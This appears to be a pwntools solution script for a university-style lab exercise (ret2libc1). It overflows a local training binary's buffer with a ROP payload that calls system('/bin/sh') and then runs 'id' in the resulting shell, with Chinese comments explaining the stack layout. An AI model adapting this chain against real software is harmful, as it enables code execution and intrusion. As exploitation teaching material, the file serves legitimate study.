#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc1 —— 实验 2A 第 4 题
目标：有 system@plt，也有 "/bin/sh"（在 rodata），手动构造 cdecl 栈帧直接调 system：
          [返回地址占位][参数 = "/bin/sh"]
运行：python3 ret2libc1.py [-i]
"""
import os
import sys
from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
TARGET = os.path.normpath(os.path.join(HERE, '..', 'targets', 'ret2libc1'))

context(log_level='info', arch='i386', os='linux')
elf = ELF(TARGET, checksec=False)

OFFSET = 108

def main():
    system_plt = elf.plt['system']
    sh = elf.symbols['sh_str']
    log.info('system@plt = %#x', system_plt)
    log.info('"/bin/sh"  = %#x', sh)

    p = process(TARGET)
    p.recvuntil(b'challenge!\n')

    # system() 被 ret 进入时，并不知道自己不是被 call 进来的，
    # 它只按 cdecl 约定去 [esp+4] 取第一个参数 —— 所以中间垫一个占位返回地址。
    payload = flat(b'A' * OFFSET, system_plt, 0xdeadbeef, sh)
    p.sendline(payload)

    if '-i' in sys.argv:
        p.interactive()
        return

    sleep(0.3)   # 等 shell 起来：gets 会预读 stdin，立刻发命令可能被吞掉
    p.sendline(b'echo PWNED_ret2libc1; id; echo DONE_ret2libc1')
    out = p.recvuntil(b'DONE_ret2libc1', timeout=5)
    print(out.decode('utf-8', 'replace').strip())
    assert b'uid=0' in out
    log.success('ret2libc1 利用成功')

if __name__ == '__main__':
    main()
